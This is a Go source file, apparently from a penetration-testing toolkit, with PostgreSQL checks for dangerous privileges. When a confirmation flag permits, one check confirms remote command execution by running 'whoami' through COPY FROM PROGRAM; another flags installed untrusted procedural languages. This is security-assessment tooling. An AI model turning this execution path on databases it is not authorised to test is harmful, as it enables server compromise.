package postgres

import (
	"context"
	"database/sql"
	"fmt"
	"strings"
	"time"

	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/module"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/state"
)

// CopyFromProgram is "the Postgres equivalent of xp_cmdshell" per the
// spec: available when superuser OR a member of
// pg_execute_server_program, logged as its own finding
// (CVE-2019-9193 territory), and "never run without
// --confirm-exploit."
type CopyFromProgram struct{}

func (CopyFromProgram) Name() string { return "postgres.copy_from_program" }

const actionCopyFromProgram = "copy_from_program"

func (CopyFromProgram) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	snap := db.Snapshot()
	if snap.PrivilegeLevel != "superuser" && !hasGrant(snap.Fingerprint.Grants, "pg_execute_server_program") {
		return nil, nil
	}

	details := map[string]string{"login": snap.User}
	executed, err := rc.Gate.Act(actionCopyFromProgram, func() error {
		out, runErr := runCopyFromProgram(rc)
		if runErr == nil {
			details["command_output"] = out
		}
		return runErr
	})
	if err != nil {
		rc.Log.Warnf("postgres.copy_from_program: confirmation run failed: %v", err)
	}

	return &state.Finding{
		Type:     state.TypePGCopyFromProgramRCE,
		Severity: "critical",
		Module:   CopyFromProgram{}.Name(),
		Executed: executed && err == nil,
		Details:  details,
	}, nil
}

// runCopyFromProgram pins a single connection (see dbconn.WithDedicatedConn)
// because CREATE TEMP TABLE / COPY / SELECT share session-local state —
// a temp table created on one pooled connection does not exist on
// another.
func runCopyFromProgram(rc *module.RunContext) (string, error) {
	var output string
	timeout := time.Duration(rc.Timing.QueryTimeoutSeconds) * time.Second
	err := rc.Conn.WithDedicatedConn(rc.Ctx, timeout, func(ctx context.Context, conn *sql.Conn) error {
		if _, err := conn.ExecContext(ctx, "CREATE TEMP TABLE dbloot_copy_test (output text)"); err != nil {
			return fmt.Errorf("creating temp table: %w", err)
		}
		if _, err := conn.ExecContext(ctx, "COPY dbloot_copy_test FROM PROGRAM 'whoami'"); err != nil {
			return fmt.Errorf("COPY FROM PROGRAM: %w", err)
		}
		return conn.QueryRowContext(ctx, "SELECT output FROM dbloot_copy_test LIMIT 1").Scan(&output)
	})
	return output, err
}

// UntrustedLanguages checks pg_language / pg_available_extensions for
// plpythonu/plperlu/plsh — "an installed untrusted language plus
// superuser makes CREATE FUNCTION arbitrary code exec, a path a tool
// that only checks COPY would walk straight past." Flag-only: actually
// creating a function and calling it is a further exploitation step
// this check deliberately stops short of, since the spec doesn't name
// it as a gated action the way COPY FROM PROGRAM is.
type UntrustedLanguages struct{}

func (UntrustedLanguages) Name() string { return "postgres.untrusted_languages" }

var untrustedLanguageNames = []string{"plpythonu", "plperlu", "plsh"}

func (UntrustedLanguages) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	installed, err := queryInstalledLanguages(rc)
	if err != nil {
		rc.Log.Warnf("postgres.untrusted_languages: pg_language lookup failed: %v", err)
		return nil, nil
	}

	for _, lang := range untrustedLanguageNames {
		if !installed[lang] {
			continue
		}
		db.AddFinding(state.Finding{
			Type:     state.TypePGUntrustedLanguage,
			Severity: "high",
			Module:   UntrustedLanguages{}.Name(),
			Details:  map[string]string{"language": lang},
		})
	}
	return nil, nil
}

func queryInstalledLanguages(rc *module.RunContext) (map[string]bool, error) {
	rows, cancel, err := rc.Conn.Query(rc.Ctx, "SELECT lanname FROM pg_language WHERE lanname = ANY($1)", pqStringArray(untrustedLanguageNames))
	if err != nil {
		return nil, err
	}
	defer cancel()
	defer rows.Close()

	installed := map[string]bool{}
	for rows.Next() {
		var name string
		if err := rows.Scan(&name); err != nil {
			return installed, err
		}
		installed[name] = true
	}
	return installed, rows.Err()
}

// pqStringArray renders a Go string slice as a Postgres array literal
// ('{a,b,c}') for use with = ANY($1) — lib/pq doesn't implement
// database/sql/driver.Valuer for []string on its own, and this keeps
// the query parameterized (no string concatenation of the language
// names into the SQL text) rather than building an IN (...) clause by
// hand.
func pqStringArray(ss []string) string {
	quoted := make([]string, len(ss))
	for i, s := range ss {
		quoted[i] = `"` + strings.ReplaceAll(s, `"`, `\"`) + `"`
	}
	return "{" + strings.Join(quoted, ",") + "}"
}
